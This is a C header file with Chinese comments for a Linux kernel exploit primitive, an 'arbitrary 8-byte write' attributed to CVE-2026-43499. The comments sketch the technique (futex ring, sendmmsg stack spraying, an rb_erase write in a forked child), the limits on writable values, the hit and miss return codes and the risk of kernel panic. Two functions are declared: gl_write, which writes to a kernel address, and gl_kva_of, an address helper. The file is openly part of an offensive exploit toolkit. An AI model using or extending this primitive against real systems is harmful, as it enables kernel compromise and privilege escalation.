/*
 * gl_prim.h — 零写原语（CVE-2026-43499 的"任意 8 字节写"）
 *
 * 语义：把 value 写到内核地址 target。
 * 实现：内部 fork 一个子进程做 futex 环 + sendmmsg 栈喷洒 + rb_erase 写，
 *       父进程读指纹判定结果。**不 exec、不经 shell**，因此没有
 *       LD_PRELOAD 继承 / 管道 EOF / 孤儿进程 这些问题。
 *
 * 值域限制（不是 bug，是原语本身的性质）：
 *   value ∈ {0,1,2,3} ∪ {已映射且可写的用户页地址}
 *   写入用户页地址时，内核会二次写 *(value&~3 + 8) 与 (+0x10)，
 *   所以该页必须在本进程已映射并预触发（本模块自动处理）。
 */
#ifndef GL_PRIM_H
#define GL_PRIM_H

/* 返回值：
 *    1  命中（子进程执行到了 _raw_spin_trylock，T[0]==0x10001）
 *    0  未命中（原语竞态没打中；安全，可重试）
 *   -1  启动失败（mmap/fork/socketpair 出错）
 * 注意：命中 ≠ 一定写成功，也 ≠ 一定没 panic —— 见 skills/references/01-primitive.md。
 */
int gl_write(unsigned long target, unsigned long value);
unsigned long gl_kva_of(unsigned long uaddr);

#endif /* GL_PRIM_H */
